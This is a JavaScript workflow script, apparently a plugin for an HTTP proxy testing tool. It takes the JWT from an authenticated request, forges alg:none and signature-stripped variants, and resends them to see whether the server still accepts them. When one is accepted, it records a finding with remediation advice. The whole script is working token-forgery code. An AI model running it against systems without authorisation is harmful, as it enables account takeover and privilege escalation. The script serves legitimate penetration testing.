/**
 * ============================================================================
 *  ACTIVE WORKFLOW — JWT alg:none / Signature-Strip Prober
 * ============================================================================
 *  WHAT IT DOES
 *    Finds a JWT in the request (Authorization: Bearer / cookie), rebuilds it
 *    with alg:"none" and NO signature (and a signature-stripped variant), resends
 *    and compares: if the server still accepts it (same success as the original),
 *    signature verification is broken — forge any claims.
 *
 *  HOW TO RUN  (ACTIVE — right-click an AUTHENTICATED request)
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("no request"); return; }
  const headerVal = (o, n) => { const h = (o.getHeaders && o.getHeaders()) || {}; const l = n.toLowerCase(); for (const k in h) if (k.toLowerCase() === l) return (h[k] || []).join(", "); return ""; };
  const auth = headerVal(request, "authorization");
  const cookie = headerVal(request, "cookie");
  const jwtRe = /eyJ[A-Za-z0-9_-]{5,}\.eyJ[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]*/;
  const src = jwtRe.exec(auth) || jwtRe.exec(cookie);
  if (!src) { sdk.console.log("JWT none: no JWT in Authorization/Cookie."); return; }
  const token = src[0];
  const bodyStr = (b) => { try { if (b && b.toText) return b.toText(); if (b && b.toRaw) return sdk.asString(b.toRaw()); return b ? sdk.asString(b) : ""; } catch (e) { return ""; } };
  // base64url helpers
  const b64u = (s) => { let o = ""; const b = typeof btoa === "function" ? btoa(s) : Buffer.from(s).toString("base64"); return b.replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, ""); };
  const parts = token.split(".");
  let payloadSeg = parts[1];
  const noneHeader = b64u(JSON.stringify({ alg: "none", typ: "JWT" }));
  const forged = [`${noneHeader}.${payloadSeg}.`, `${parts[0]}.${payloadSeg}.`]; // alg:none, and sig-stripped

  // baseline
  let base; try { base = await sdk.requests.send(request.toSpec()); } catch (e) { sdk.console.log("JWT none: baseline failed"); return; }
  const baseCode = base.response.getCode();
  const baseLen = bodyStr(base.response.getBody()).length;

  let hit = false;
  for (const ft of forged) {
    const spec = request.toSpec();
    if (auth.indexOf(token) !== -1) { try { spec.setHeader("Authorization", auth.replace(token, ft)); } catch (e) { continue; } }
    else { try { spec.setHeader("Cookie", cookie.replace(token, ft)); } catch (e) { continue; } }
    let res; try { res = await sdk.requests.send(spec); } catch (e) { continue; }
    const code = res.response.getCode();
    const len = bodyStr(res.response.getBody()).length;
    const stillOk = code === baseCode && code < 400 && Math.abs(len - baseLen) < Math.max(50, baseLen * 0.2);
    if (stillOk) {
      hit = true;
      sdk.console.log(`[JWT none] forged token accepted (code ${code}): ${ft.slice(0,20)}...`);
      await sdk.findings.create({ title: `JWT signature not verified (alg:none / strip)`, description: `${request.getPath()} (${request.getHost()}) accepted a JWT whose signature was removed (alg:none or stripped) with the same success as the original (status ${code}). An attacker can forge arbitrary claims (user id, role=admin). Fix: reject alg:none, pin the expected algorithm, always verify the signature. See the JWT explainer + payloads/jwt/.`, reporter: "Active: JWT none Prober", request: res.request });
      break;
    }
  }
  if (!hit) sdk.console.log("JWT none: forged tokens were rejected (good).");
}
